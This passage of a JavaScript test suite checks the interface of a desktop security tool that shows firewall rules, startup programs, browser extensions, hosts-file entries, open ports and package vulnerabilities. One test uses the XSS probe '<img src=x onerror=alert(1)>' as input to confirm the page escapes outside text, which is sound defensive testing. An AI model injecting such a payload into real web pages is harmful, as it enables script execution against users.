  assert.deepEqual([field.hidden, p.$("firewall-block").hidden], [true, true]);
});

test("the firewall blocks a program by its number, and shows the rules of others without a button", async () => {
  const p = await opened(views(), "to-firewall");
  assert.deepEqual(p.rows("firewall"), ["old.exe | Allowed | Blocked | 1 address"]);
  p.row("firewall", 0).onclick();
  await p.click("Block it");
  await p.click("Only at home");
  await p.to("firewall-choose");
  assert.deepEqual(p.asked, ["firewall/set?id=3&to=block", "firewall/set?id=3&to=home", "firewall/choose"]);
  await p.to("tab-made");
  p.row("firewall", 0).onclick();
  assert.match(p.$("firewall-details").textContent, /Oopsdex made this rule/);
  assert.equal(p.$("firewall-details").querySelectorAll("button").length, 0);
  await p.to("tab-kinds");
  assert.deepEqual(p.rows("firewall"), ["Fine: At home | On | Only programs with a rule | Yes"]);
  p.gives.firewall = () => fires({ programs: [{ ...fires().programs[0], mark: "bad", actions: ["again", "allow"] }] });
  await p.to("tab-allowed");
  p.row("firewall", 0).onclick();
  await p.click("Block it there too");
  await p.click("Allow it again");
  assert.deepEqual(p.asked.slice(-2), ["firewall/again?id=3", "firewall/set?id=3&to=allow"]);
});

test("a computer of a company shows everything, and changes nothing", async () => {
  const p = page(views());
  const locked = "You can't change this here.";
  p.gives.rules = () => ruled({ locked, level: "locked", lines: ruled().lines.map((l) => ({ ...l, fixed: locked })) });
  p.gives.users = () => people({ locked });
  p.gives.firewall = () => fires({ locked });
  await p.settle();
  await p.to("to-rules");
  assert.equal(p.$("rules-locked").textContent, locked);
  assert.equal(p.$("level-back").checkVisibility(), false, "nobody can change it on the page Users");
  assert.ok(["normal", "strict", "locked"].every((l) => p.$("level-" + l).disabled));
  await p.to("to-users");
  assert.equal(p.$("users-add").hidden, true);
  await p.to("to-firewall");
  assert.equal(p.$("firewall-choose").hidden, true);
  assert.match(p.$("firewall-state").textContent, /You can't change this here\.$/);
});

// ---- Tables and tabs ----

test("the arrows choose the next row, Tab leaves the table, and the choice stays when something is new", async () => {
  const all = ["alpha", "beta", "gamma"].map((name) => start(name));
  const p = await opened(views({ starts: all }), "to-starts");
  assert.equal(p.$("starts-details").hidden, true); // nobody chose one, and none is dangerous
  assert.deepEqual([0, 1, 2].map((n) => p.row("starts", n).tabIndex), [0, -1, -1]);
  p.press("starts-table", "ArrowDown");
  p.press("starts-table", "ArrowDown");
  assert.equal(p.document.activeElement, p.row("starts", 1));
  assert.equal(p.row("starts", 1).values["aria-selected"], "true");
  assert.match(p.$("starts-details").textContent, /^beta.*\/opt\/beta$/);
  await p.show(views({ starts: [start("new one", { new: "14:20" }), ...all] }));
  assert.equal(p.document.activeElement, p.row("starts", 2)); // the same row, at another place
  assert.match(p.$("starts-details").textContent, /^beta/);
  p.press("starts-table", "End");
  p.press("starts-table", "ArrowDown");
  assert.match(p.$("starts-details").textContent, /^gamma/);
  p.press("starts-table", "Home");
  assert.match(p.$("starts-details").textContent, /^new one.*New since14:20/);
  p.row("starts", 1).onclick();
  assert.match(p.$("starts-details").textContent, /^alpha/);
});

test("a search only shows the rows with this word, and says when there is none", async () => {
  const p = await opened(views({ starts: [start("Alpha"), start("beta", { from: "a service" })] }), "to-starts");
  const search = (value) => p.$("starts-find").oninput({ target: { value } });
  search("ALPHA ");
  assert.deepEqual(p.rows("starts"), ["Alpha | HKCU\\Run | No warning sign | Yes"]);
  search("service");
  assert.equal(p.rows("starts").length, 1);
  search("nothing like this");
  assert.equal(p.$("starts-empty").textContent, "Nothing here fits your search.");
  assert.equal(p.$("starts-empty").hidden, false);
  search("");
  assert.equal(p.rows("starts").length, 2);
  assert.equal(p.$("starts-empty").hidden, true);
});

test("a program that somebody turned off in Windows says so, and its warning stays", async () => {
  const off = start("gamma", { off: true, changed: "30 December 2026, 21:14" });
  const p = await opened(views({ top: "item", items: [item(1, "alpha", { off: true })], starts: [start("alpha", { item: 1, off: true }), start("beta"), off] }), "to-starts");
  assert.deepEqual(p.rows("starts"), ["Look at it: alpha | a file | In an unusual folder, turned off | Yes", "beta | HKCU\\Run | No warning sign | Yes", "gamma | HKCU\\Run | Turned off | Yes"]);
  assert.match(p.$("starts-details").textContent, /Somebody turned it off, so/);
  p.row("starts", 2).onclick();
  assert.match(p.$("starts-details").textContent, /File changed30 December 2026, 21:14StatusTurned off/);
  p.row("starts", 1).onclick();
  assert.doesNotMatch(p.$("starts-details").textContent, /File changed|turned off/i); // nobody knows the time
});

test("the arrows open the next tab", async () => {
  const p = await opened(views(), "to-settings");
  const now = () => p.$("settings-tabs").querySelectorAll("button").filter((b) => b.values["aria-selected"] === "true").map((b) => b.id);
  assert.deepEqual(now(), ["tab-general"]);
  p.press("settings-tabs", "ArrowRight");
  assert.deepEqual([now(), p.document.activeElement.id], [["tab-updates"], "tab-updates"]);
  assert.deepEqual(["general", "updates", "about"].map((t) => p.$("settings-" + t).hidden), [true, false, true]);
  p.press("settings-tabs", "End");
  p.press("settings-tabs", "ArrowRight");
  assert.deepEqual(now(), ["tab-general"]);
  assert.deepEqual(p.$("settings-tabs").querySelectorAll("button").map((b) => b.tabIndex), [0, -1, -1]);
});

test("text from outside never becomes a part of the page", async () => {
  const bad = "<img src=x onerror=alert(1)>";
  const p = await opened(views({ starts: [start(bad, { from: bad, command: bad })], programs: [program(bad, 1)], noProgram: "" }), "to-starts");
  p.row("starts", 0).onclick();
  await p.to("to-net");
  p.row("net", 0).onclick();
  for (const id of ["starts", "net"]) {
    assert.equal(p.$(id).querySelectorAll("img").length, 0);
    assert.ok(p.$(id + "-table").textContent.includes(bad) && p.$(id + "-details").textContent.includes(bad));
  }
});

// ---- Starts by itself ----

test("what somebody should look at is above the others, and nobody says that one is safe", async () => {
  const p = await opened(views({ top: "item", items: [item(1, "Updater")], starts: [start("Steam"), start("Tool", { new: "14:20", signed: "no" }), start("Updater", { item: 1, signed: "" })] }), "to-starts");
  assert.deepEqual(p.rows("starts"), ["Look at it: Updater | a file | In an unusual folder | Not known", "New: Tool | HKCU\\Run | New since 14:20 | No", "Steam | HKCU\\Run | No warning sign | Yes"]);
  assert.match(p.$("starts-details").textContent, /What to doDo this:OneTwoShow the command/);
  await p.click("Open its folder");
  assert.deepEqual(p.asked, ["folder?id=1"]);
  assert.doesNotMatch(p.$("starts").textContent, /\b(safe|clean)\b/i);
});

test("the script behind a program like Node.js is on the page", async () => {
  const p = await opened(views({ items: [item(1, "Updater", { script: "/tmp/a.js" })], starts: [start("Updater", { item: 1 }), start("Tool", { script: "/opt/b.js" })] }), "to-starts");
  assert.match(p.$("starts-details").textContent, /It runs \/tmp\/a\.js\. Started by a file\./);
  p.row("starts", 1).onclick();
  assert.match(p.$("starts-details").textContent, /Runs\/opt\/b\.js/);
});

test("extensions that came from a file, and places that nobody could read", async () => {
  const one = { name: "local.theme", editor: "Cursor", says: "Came from a file", mark: "ask" };
  const p = await opened(views({ extensions: [one], editors: [one, { name: "ms-python.python", editor: "VS Code", says: "From the store", mark: "ok" }], unread: ["/etc/secret"] }), "to-starts", "tab-editors");
  assert.equal(p.$("count-editors").querySelector("span").textContent, "1");
  assert.deepEqual(p.rows("starts"), ["Nobody knows: local.theme | Cursor | Came from a file", "Fine: ms-python.python | VS Code | From the store"]);
  assert.equal(p.$("starts-table").className, "wide3");
  await p.click("I know it");
  assert.deepEqual(p.asked, ["extensions"]);
  assert.equal(p.$("starts-answer").textContent, "Oopsdex won't ask about this extension again. Nothing else needs you right now.See what you know");
  await p.to("tab-unread");
  assert.deepEqual(p.rows("starts"), ["Nobody knows: /etc/secret"]);
  await p.show(views()); // everything can be read now
  assert.equal(p.$("tab-unread").hidden, true);
  assert.equal(p.$("tab-programs").values["aria-selected"], "true");
});

test("somebody can turn a program off, and on again", async () => {
  const all = [start("alpha", { turn: 5, turns: "user" }), start("beta", { turn: 6, turns: "user", off: true }), start("gamma", { turn: 0, turns: "admin" }), start("a task", { turn: 0, turns: "" })];
  const p = await opened(views({ starts: all }), "to-starts");
  p.row("starts", 0).onclick();
  await p.click("Turn it off");
  assert.match(p.$("sure").textContent, /Turn off alpha\?Then it doesn't start with the computer any more.*You can turn it on again here\. It starts with: \/opt\/alpha/);
  p.$("sure-no").onclick();
  assert.deepEqual(p.asked, []);
  await p.click("Turn it off");
  await p.click("Turn it off", p.$("sure"));
  assert.match(p.$("starts-answer").textContent, /^alpha doesn't start with the computer any more\. What runs right now goes on\..*turn it on again here/);
  p.row("starts", 1).onclick();
  await p.click("Turn it on again");
  assert.match(p.$("starts-answer").textContent, /^beta starts with the computer again\./);
  assert.deepEqual(p.asked, ["turn?off=true&id=5", "turn?off=false&id=6"]);
  p.row("starts", 2).onclick();
  assert.match(p.$("starts-details").textContent, /for all users.*administrator can turn it off, in the Task Manager/);
  p.row("starts", 3).onclick();
  for (const text of ["Turn it off", "Turn it on again"]) assert.equal(p.button(text), undefined);
  // A program with a warning has it too, but not if it is gone.
  await p.show(views({ top: "item", items: [item(1, "strange", { turn: 7, turns: "user" })] }));
  await p.click("Turn it off");
  await p.click("Turn it off", p.$("sure"));
  assert.equal(p.asked.at(-1), "turn?off=true&id=7");
  await p.show(views({ top: "item", items: [item(1, "strange", { turn: 7, turns: "user", gone: true })] }));
  assert.equal(p.button("Turn it off"), undefined);
});

test("a double click doesn't turn a program on again", async () => {
  const p = await opened(views({ starts: [start("alpha", { turn: 5, turns: "user" })] }), "to-starts");
  p.row("starts", 0).onclick();
  p.now += 2000;
  p.view = views({ starts: [start("alpha", { turn: 5, turns: "user", off: true })] });
  p.button("Turn it off").onclick();
  p.now += 1000;
  p.button("Turn it off", p.$("sure")).onclick();
  await p.settle();
  p.now += 300;
  p.button("Turn it on again").onclick();
  await p.settle();
  assert.deepEqual(p.asked, ["turn?off=true&id=5"]);
  await p.click("Turn it on again"); // later, it is what somebody wants
  assert.deepEqual(p.asked, ["turn?off=true&id=5", "turn?off=false&id=5"]);
});

test("what nobody could read is never the same as nothing found", async () => {
  const p = await opened(views({ hostsClosed: true, browsersClosed: true }), "to-net", "tab-hosts");
  assert.equal(p.$("net-empty").textContent, "Oopsdex couldn't read the hosts file, so nobody knows.");
  await p.to("to-starts", "tab-browsers");
  assert.match(p.$("starts-empty").textContent, /couldn't read all of your browsers, so nobody knows/);
});

test("browser extensions from outside of the store are a question", async () => {
  const pdf = { id: 7, name: "Quick PDF 1.2.0", browser: "Chrome", profiles: "Default", says: "From a folder", why: "Somebody loaded it.", folder: "C:\\Temp\\pdf", all: true, page: "chrome://extensions" };
  const known = { ...pdf, id: 0, name: "My own", folder: "", all: false };
  const p = await opened(views({ browsers: [known, pdf] }));
  assert.match(p.$("protection").textContent, /Browser extensions1 didn't come in the normal way\. Do you know it\?/);
  await p.click("Look", p.$("protection"));
  assert.equal(p.$("tab-browsers").values["aria-selected"], "true");
  assert.equal(p.$("count-browsers").querySelector("span").textContent, "1");
  assert.deepEqual(p.rows("starts"), ["Nobody knows: Quick PDF 1.2.0 | Chrome | From a folder | All websites", "My own | Chrome | From a folder, and you know it | Some"]);
  assert.match(p.$("starts-details").textContent, /Somebody loaded it\..*All websites.*chrome:\/\/extensions/);
  await p.click("I know it");
  assert.deepEqual(p.asked, ["browser?id=7"]);
  assert.match(p.$("starts-answer").textContent, /^Oopsdex won't ask about Quick PDF 1\.2\.0 again\./);
  p.row("starts", 1).onclick();
  assert.equal(p.button("I know it"), undefined);
  assert.match(p.$("starts-details").textContent, /There you can turn it off or remove it/);
  await p.show(views({ browsers: [{ ...pdf, id: 9, fixed: true }] }));
  p.row("starts", 0).onclick();
  assert.match(p.$("starts-details").textContent, /only who made the policy can remove it/);
  await p.show(views({ browsersLooked: false }));
  assert.equal(p.$("starts-empty").textContent, "Oopsdex is looking.");
  await p.show(views());
  assert.equal(p.$("starts-empty").textContent, "Oopsdex found none that came from outside the store.");
});

test("a strange line in the hosts file is on Home and on its own tab", async () => {
  const one = { id: 4, name: "update.microsoft.com", line: 3, text: "0.0.0.0 update.microsoft.com", file: "/etc/hosts", why: "No updates.", do: "Delete the line." };
  const p = await opened(views({ top: "hosts", title: "A name on the internet leads somewhere else", hosts: [{ ...one, id: 0, name: "my.example.com" }, one] }));
  assert.equal(p.$("more").hidden, true);
  assert.equal(p.$("count-net").querySelector("span").textContent, "1");
  await p.click("See what to do", p.$("home"));
  assert.deepEqual(p.rows("net"), ["Look at it: update.microsoft.com | 0.0.0.0 | 3 | Look at it", "my.example.com | 0.0.0.0 | 3 | You know it"]);
  assert.match(p.$("net-details").textContent, /No updates\..*Delete the line\.Line 3 of \/etc\/hosts0\.0\.0\.0 update/);
  await p.click("I know this line");
  assert.deepEqual(p.asked, ["host?id=4"]);
  await p.show(views());
  assert.equal(p.$("net-empty").textContent, "Oopsdex found no strange line in the hosts file.");
  await p.to("tab-list");
  assert.match(p.$("net-empty").textContent, /No program/);
  // Something else is more important.
  await p.show(views({ top: "item", items: [item(1, "alpha")], hosts: [one, { ...one, id: 5 }] }));
  await p.to("to-home");
  assert.match(p.$("more").textContent, /Your hosts file.*update\.microsoft\.com leads somewhere else, and 1 more/);
});

test("open ports: who waits for a connection, and only a database that others can reach is a question", async () => {
  const one = { name: "node", file: "/usr/bin/node", port: 3000, at: "all addresses of this computer", open: true, service: "", risk: "" };
  const p = await opened(views({ programs: [program("chat", 1)] }));
  let asks = 0, now = { ports: [{ ...one, name: "", file: "", port: 5432, service: "PostgreSQL", risk: "It has data." }, one, { ...one, name: "redis", port: 6379, open: false, service: "Redis" }], hidden: "" };
  p.gives.ports = () => (asks++, { title: "x", ...now });
  await p.to("to-net");
  assert.equal(asks, 0); // only this page looks at them
  await p.to("to-ports");
  assert.equal(asks, 1);
  assert.deepEqual(p.rows("ports"), ["Nobody knows: Another program | PostgreSQL | Your network too | 5432", "node |  | Your network too | 3000", "redis | Redis | Only this computer | 6379"]);
  const says = () => p.$("ports-details").textContent;
  assert.match(says(), /Only an administrator can see which program it is\.This is the usual port of PostgreSQL\. It has data\..*like 127\.0\.0\.1:5432:5432\./);
  p.row("ports", 1).onclick();
  assert.doesNotMatch(says(), /What to do|administrator/);
  assert.match(says(), /others in your network if your firewall allows it/);
  p.row("ports", 2).onclick();
  assert.match(says(), /Only programs on this computer/);
  // A new look comes only after some seconds.
  p.now = 20000;
  await p.show(views());
  assert.equal(asks, 2);
  await p.show(views());
  assert.equal(asks, 2);
  p.now += 6000;
  now = { ports: [], hidden: "Oopsdex couldn't see the programs of other users." };
  await p.show(views());
  assert.equal(p.$("ports-empty").textContent, now.hidden);
  p.now += 6000;
  now = { ports: [], hidden: "" };
  await p.show(views());
  assert.equal(p.$("ports-empty").textContent, "No program waits for a connection.");
  assert.deepEqual(p.asked, []);
});

test("somebody pastes an error, and sees its cause and its fix", async () => {
  const one = { id: 7, title: "Two versions", text: "npm error code ERESOLVE", line: 0, count: 1, cause: [{ kind: "text", text: "See `react`.", number: "", in: false }], fix: [{ kind: "step", text: "Install it:", number: "1", in: false }, { kind: "code", text: "npm install", number: "", in: true }], links: ["npmjs.com"] };
  const p = await opened(views(), "to-errors");
  assert.equal(p.$("errors-result").hidden, true);
  p.gives.errors = p.answers["errors/look"] = () => lookedUp({ findings: [one] });
  p.$("errors-text").value = "npm error <b>code</b> ERESOLVE";
  await p.click("Explain it");
  assert.deepEqual(p.pasted, [["errors/look", "npm error <b>code</b> ERESOLVE"]]);
  assert.equal(p.$("errors-frame").hidden, true); // one alone needs no list
  assert.match(p.$("errors-details").textContent, /^Two versionsnpm error code ERESOLVECauseSee react\.Fix1Install it:npm installRead more on npmjs\.com$/);
  await p.click("Read more on npmjs.com");
  assert.deepEqual(p.asked, ["errors/link?id=7&n=0"]);
  // More than one is a list. A guess says that it is one, and an unknown error has a way to add it.
  p.gives.errors = p.answers["errors/look"] = () => lookedUp({ similar: [{ ...one, id: 8, text: "" }], others: [{ text: "Error: flux", line: 1200 }] });
  p.$("errors-text").onkeydown({ key: "Enter", ctrlKey: true, preventDefault() {} });
  await p.settle();
  assert.deepEqual(p.rows("errors"), ["Nobody knows: Two versions | Similar | ", "Nobody knows: Error: flux | 1200 | "]);
  assert.match(p.$("errors-details").textContent, /This is a guess/);
  p.row("errors", 1).onclick();
  await p.click("Add it on GitHub");
  assert.equal(p.asked.at(-1), "link?to=report");
  // A very long text comes as a file.
  p.pasted.length = 0;
  p.$("errors-text").value = "x".repeat(300001);
  await p.click("Explain it");
  assert.deepEqual(p.pasted, []);
  assert.match(p.$("problem").textContent, /Open it as a file/);
  p.fails = { says: "Paste an error first." };
  p.$("errors-text").value = "";
  await p.click("Explain it");
  assert.match(p.$("problem").textContent, /Paste an error first/);
});

test("one error that nobody knows says what to do next", async () => {
  const p = await opened(views());
  p.gives.errors = p.answers["errors/look"] = () => lookedUp({ title: "Oopsdex doesn't know this error", others: [{ text: "Error: flux", line: 1 }] });
  await p.to("to-errors");
  assert.match(p.$("errors-details").textContent, /Error: flux.*Search for this line on the internet, without passwords and names\./);
  assert.ok(p.button("Add it on GitHub"));
});

test("packages: it shows what it would send, and sends it only after a click", async () => {
  const p = await opened(views(), "to-packages");
  assert.equal(p.$("packages-ask").hidden, true);
  const found = bought({ state: "found", title: "shop has 1 package", text: "Nothing is sent yet.", count: 1, sends: [{ name: "lodash", version: "4.17.20", from: "npm" }], notes: ["1 package comes from another place."] });
  p.gives.packages = () => found;
  await p.click("Choose a project");
  assert.deepEqual(p.asked, ["packages/choose"]);
  assert.deepEqual(p.rows("packages"), ["lodash | 4.17.20 | npm"]);
  assert.match(p.$("packages-result").textContent, /Nothing is sent yet\.1 package comes from another place/);
  p.gives.packages = () => bought({ ...found, state: "asking", title: "Asking OSV.dev" });
  await p.click("Ask OSV.dev");
  assert.deepEqual(p.asked, ["packages/choose", "packages/ask?sure=true"]);
  assert.equal(p.button("Ask OSV.dev"), undefined);
  const one = { name: "lodash 4.17.20", files: "package-lock.json", how: "High", fixed: "4.17.21", bad: false, problems: [{ id: 3, title: "Command <b>Injection", how: "High", name: "CVE-2021-23337", use: "" }], more: 1, todo: ["Update to 4.17.21 or newer:"], updates: ["npm install lodash@4.17.21"], else: "" };
  p.gives.packages = () => bought({ ...found, state: "done", packages: [one, { ...one, name: "evil 1.0.0", how: "Malware", bad: true, todo: ["Remove it now."], updates: [] }] });
  await p.click("Stop", p.$("packages"));
  assert.deepEqual(p.rows("packages"), ["Look at it: lodash 4.17.20 | 2 | High | 4.17.21", "Look at it: evil 1.0.0 | 2 | Malware | Remove it"]);
  assert.match(p.$("packages-details").textContent, /Command <b>InjectionHigh, CVE-2021-23337.*And 1 more problem\.What to doUpdate to 4\.17\.21 or newer:npm install lodash@4\.17\.21$/);
  await p.click("Read more about CVE-2021-23337");
  assert.equal(p.asked.at(-1), "packages/link?id=3");
  // Nothing found never looks like nobody asked.
  p.gives.packages = () => bought({ ...found, state: "failed", title: "Nobody knows yet", mark: "ask" });
  await p.show(views());
  assert.match(p.$("packages-result").textContent, /^Nobody knows yet/);
  assert.equal(p.button("Ask OSV.dev").hidden, false);
});

test("somebody pastes a log, and gets it back without secrets", async () => {
  const p = await opened(views(), "to-secrets");
  assert.equal(p.$("secrets-details").hidden, true);
  p.gives.secrets = p.answers["secrets/hide"] = () => ({ state: "done", title: "This text is ready", says: "Hid 1 secret. Read it before you share it.", text: "password=[hidden] <b>", more: false });
  p.$("secrets-text").value = "password=geheim123 <b>";
  for (const what of ["emails", "ips", "users"]) p.$("secrets-" + what).checked = true;
  p.$("secrets-ips").checked = false;
  await p.click("Hide secrets", p.$("secrets"));
  assert.deepEqual(p.pasted, [["secrets/hide?ips=keep", "password=geheim123 <b>"]]);
  assert.match(p.$("secrets-result").textContent, /Hid 1 secret\. Read it before you share it/);
  assert.match(p.$("secrets-details").textContent, /password=\[hidden\] <b>$/);
  await p.click("Copy it");
  await p.click("Save as a file");
  await p.click("Open a log", p.$("secrets"));
  p.gives.secrets = () => ({ state: "ready", title: "", says: "", text: "", more: false });
  await p.click("Forget it");
  assert.match(p.$("secrets-answer").textContent, /^Oopsdex forgot this log\. It is gone from this window too\./);
  assert.deepEqual(p.asked, ["secrets/copy", "secrets/save", "secrets/open?ips=keep", "secrets/forget"]);
  assert.equal(p.$("secrets-text").value, ""); // the passwords were in there too
  assert.equal(p.$("secrets-details").hidden, true);
  assert.equal(p.$("secrets-result").hidden, true);
});

test("a log that Oopsdex reads can be stopped", async () => {
  const p = await opened(views());
  p.gives.errors = () => lookedUp({ state: "running", title: "Reading app.log" });
  await p.to("to-errors");
  await p.click("Stop");
  await p.click("Open a log");
  assert.deepEqual(p.asked, ["errors/stop", "errors/open"]);
  p.gives.errors = () => lookedUp({ title: "Oopsdex found no error in app.log" });
  await p.later();
  await p.settle();
  assert.equal(p.$("errors-stop").hidden, true);
  assert.match(p.$("errors-result").textContent, /found no error in app\.log/);
});

test("a program stops only after a question that says everything that ends", async () => {
  const one = { name: "node", file: "/usr/bin/node", port: 3000, at: "127.0.0.1", open: false, service: "", risk: "", data: false, pid: 5, stop: 4, stops: "user", also: [3001], alsoUDP: [], stuck: false };
  const p = await opened(views());
  let now = { ports: [one, { ...one, name: "docker-proxy", port: 5432, pid: 9, stop: 0, stops: "docker", also: [], service: "PostgreSQL" }, { ...one, name: "other", port: 1, pid: 8, stop: 0, stops: "", also: [] }], hidden: "", said: "" };
  p.gives.ports = () => ({ title: "x", ...now });
  await p.to("to-ports");
  p.row("ports", 0).onclick();
  await p.click("Stop this program");
  const box = () => p.$("sure").textContent;
  assert.equal(p.$("sure").open, true);
  assert.match(box(), /Stop node\?The program ends, and not only this port\..*What you didn't save in it is lost.*Program\/usr\/bin\/nodeNumber \(PID\)5Closes the ports3000, 3001/);
  assert.equal(p.document.activeElement.id, "sure-no"); // the keyboard starts at Cancel
  p.$("sure-no").onclick();
  assert.deepEqual(p.asked, []);
  // The second half of a double click isn't the answer.
  await p.click("Stop this program");
  p.$("sure-yes").onclick();
  await p.settle();
  assert.deepEqual(p.asked, []);
  now = { ...now, said: "node is stopped. Its ports are free now.", ports: now.ports.slice(1) };
  await p.click("Stop node", p.$("sure"));
  assert.deepEqual(p.asked, ["ports/stop?sure=true&force=false&id=4"]);
  assert.equal(p.$("ports-answer").textContent, "node is stopped. Its ports are free now.");
  assert.match(p.$("ports-lead").textContent, /^These programs wait.*Most of this is normal/);
  assert.equal(p.button("Stop this program"), undefined);
  p.row("ports", 0).onclick();
  assert.match(p.$("ports-details").textContent, /docker stop \$\(docker ps -q --filter publish=5432\)/);
  p.row("ports", 1).onclick();
  assert.doesNotMatch(p.$("ports-details").textContent, /Stop|docker/);
  // By force is another button with another question, and a database has its own advice.
  p.asked.length = 0;
  p.now += 6000;
  now = { ports: [{ ...one, stuck: true, service: "PostgreSQL", data: true }], hidden: "", said: "" };
  await p.show(views());
  p.row("ports", 0).onclick();
  await p.click("Stop it by force");
  assert.match(box(), /by force\?.*can be damaged\. This is the usual port of PostgreSQL\. For a database, its own command/);
  await p.click("Stop it by force", p.$("sure"));
  assert.deepEqual(p.asked, ["ports/stop?sure=true&force=true&id=4"]);
});

test("a port opens in the browser, shows its folder, and its program can be paused", async () => {
  const one = { name: "node", file: "/usr/bin/node", port: 3000, at: "127.0.0.1", open: false, service: "", risk: "", data: false, pid: 5, stop: 4, stops: "user", also: [], alsoUDP: [], stuck: false, pause: true, paused: false, runs: "since 11:20, for 3 hours", folder: "/home/sara/shop", address: "http://localhost:3000", web: true };
  const p = await opened(views());
  let now = { ports: [one, { ...one, name: "tool", port: 41000, pid: 6, stop: 5, web: false, address: "http://localhost:41000", folder: "" }, { ...one, name: "", file: "", port: 22, pid: 0, stop: 0, stops: "", service: "SSH", pause: false, runs: "", folder: "", address: "", web: false }], hidden: "", said: "" };
  p.gives.ports = () => ({ title: "x", ...now });
  await p.to("to-ports");
  p.row("ports", 0).onclick();
  const says = () => p.$("ports-details").textContent, box = () => p.$("sure").textContent;
  assert.match(says(), /Folder\/home\/sara\/shopRunssince 11:20, for 3 hoursAddresshttp:\/\/localhost:3000/);
  await p.click("Open it");
  await p.click("Copy the address");
  await p.click("Show the folder");
  assert.deepEqual(p.asked, ["ports/open?sure=false&port=3000&pid=5", "ports/copy?port=3000&pid=5", "ports/folder?port=3000&pid=5"]);
  // Pause asks first, and says how to undo it.
  p.asked.length = 0;
  await p.click("Pause");
  assert.match(box(), /Pause node\?The program freezes, and it keeps its port.*waits until it goes on\. To undo it, click on “Go on”\. It stays paused, also after you quit Oopsdex.*Program\/usr\/bin\/nodeNumber \(PID\)5Keeps the port3000To wake itkill -CONT 5/);
  p.$("sure-no").onclick();
  assert.deepEqual(p.asked, []);
  await p.click("Pause");
  now = { ...now, said: "node is paused.", ports: [{ ...one, paused: true }, ...now.ports.slice(1)] };
  await p.click("Pause node", p.$("sure"));
  assert.deepEqual(p.asked, ["ports/pause?sure=true&on=true&id=4"]);
  assert.equal(p.$("ports-answer").textContent, "node is paused.");
  assert.match(p.rows("ports")[0], /^node, paused \|/);
  assert.match(says(), /answers nobody until it goes on/);
  assert.equal(p.button("Open it"), undefined); // it would wait forever
  p.asked.length = 0;
  await p.click("Go on");
  assert.match(box(), /Let node go on\?It runs again from exactly where it was.*You can pause it again/);
  now = { ...now, said: "node goes on.", ports: [one, ...now.ports.slice(1)] };
  await p.click("Go on", p.$("sure"));
  assert.deepEqual(p.asked, ["ports/pause?sure=true&on=false&id=4"]);
  // What doesn't look like a web app gets a question first.
  p.asked.length = 0;
  p.row("ports", 1).onclick();
  assert.equal(p.button("Show the folder"), undefined);
  await p.click("Open it");
  assert.deepEqual(p.asked, []);
  assert.match(box(), /Open http:\/\/localhost:41000 in your browser\?This doesn't look like a web app/);
  await p.click("Open it", p.$("sure"));
  assert.deepEqual(p.asked, ["ports/open?sure=true&port=41000&pid=6"]);
  p.row("ports", 2).onclick();
  for (const no of ["Open it", "Pause", "Go on", "Show the folder", "Stop this program"]) assert.equal(p.button(no), undefined, no);
});

test("open ports: UDP says so next to its number, and it closes with the program too", async () => {
  const one = { name: "dns", file: "C:\\dns\\dns.exe", port: 53, udp: false, at: "all addresses of this computer", open: true, service: "", risk: "", data: false, pid: 5, stop: 4, stops: "user", also: [], alsoUDP: [53, 5353], stuck: false };
  const docker = { ...one, name: "com.docker.backend", file: "", port: 27015, udp: true, pid: 9, stop: 0, stops: "docker", alsoUDP: [] };
  const p = await opened(views());
  p.gives.ports = () => ({ title: "x", ports: [one, { ...one, udp: true, also: [53], alsoUDP: [5353] }, { ...one, port: 5353, udp: true, also: [53], alsoUDP: [53] }, docker], hidden: "", said: "" });
  await p.to("to-ports");
  assert.deepEqual(p.rows("ports"), ["dns |  | Your network too | 53", "dns |  | Your network too | 53 UDP", "dns |  | Your network too | 5353 UDP", "com.docker.backend |  | Your network too | 27015 UDP"]);
  p.row("ports", 1).onclick();
  assert.match(p.$("ports-details").textContent, /dns, port 53 UDP/);
  await p.click("Stop this program");
  assert.match(p.$("sure").textContent, /Closes the ports53 UDP, 53, 5353 UDPCancel/);
  p.$("sure-no").onclick();
  p.row("ports", 0).onclick();
  assert.doesNotMatch(p.$("ports-details").textContent, /UDP/);
  await p.click("Stop this program");
  assert.match(p.$("sure").textContent, /Closes the ports53, 53 UDP, 5353 UDPCancel/);
  p.$("sure-no").onclick();
  p.row("ports", 3).onclick();
  assert.match(p.$("ports-details").textContent, /docker stop \$\(docker ps -q --filter publish=27015\/udp\)/);
  assert.deepEqual(p.asked, []);
});

test("the proxy and the DNS servers are shown, and only a proxy in a strange folder is red", async () => {
  const dns = { kind: "dns", address: "1.1.1.1", for: "Wi-Fi", hand: true, maker: "Cloudflare", near: false, here: false, program: "", file: "", strange: false };
  const p = await opened(views());
  let now = { settings: [dns, { ...dns, address: "192.168.1.1", hand: false, maker: "", near: true }], noProxy: true, hidden: "" };
  p.gives.network = () => ({ title: "x", ...now });
  await p.to("to-net", "tab-network");
  assert.deepEqual(p.rows("net"), ["Proxy |  | Oopsdex found none | ", "DNS server | Wi-Fi | 1.1.1.1 | By hand", "DNS server | Wi-Fi | 192.168.1.1 | Your network"]);
  const says = () => p.$("net-details").textContent;
  assert.equal(p.$("net-details").hidden, true);
  p.row("net", 1).onclick();
  assert.match(says(), /Made byCloudflare/);
  p.row("net", 2).onclick();
  assert.match(says(), /mostly your router/);
  p.now += 6000;
  now = { settings: [dns, { ...dns, kind: "proxy", address: "127.0.0.1:8888", for: "", program: "proxy.exe", file: "C:\\Temp\\proxy.exe", near: false, here: true, maker: "", strange: true }], noProxy: false, hidden: "" };
  await p.show(views());
  assert.deepEqual(p.rows("net").slice(1), ["Look at it: Proxy | Everything | 127.0.0.1:8888 | By hand"]);
  await p.to("to-home", "to-net");
  assert.match(says(), /is the program proxy\.exe on this computer\. It is in a folder for downloads/);
  // A DNS server on this computer isn't the router.
  p.now += 6000;
  now = { settings: [{ ...dns, kind: "auto", address: "", for: "" }, { ...dns, address: "127.0.0.1", maker: "", here: true, program: "dnsproxy" }], noProxy: false, hidden: "" };
  await p.show(views());
  assert.deepEqual(p.rows("net"), ["Proxy | Everything | Found automatically | By hand", "Nobody knows: DNS server | Wi-Fi | 127.0.0.1 | By hand"]);
  p.row("net", 1).onclick();
  assert.match(says(), /a program on this computer: dnsproxy\. .*Do you know why\?/);
  assert.doesNotMatch(says(), /mostly your router/);
  p.now += 6000;
  now = { settings: [], noProxy: false, hidden: "Oopsdex couldn't read the proxy." };
  await p.show(views());
  assert.equal(p.$("net-empty").textContent, now.hidden);
});

test("an address has its name, if the computer knows it", async () => {
  const p = await opened(views({ programs: [program("chat", 1), program("many", 3)] }));
  p.names = { "203.0.113.0": ["github.com"], "203.0.113.1": ["a.example", "b.example"] };
  await p.to("to-net");
  await p.settle();
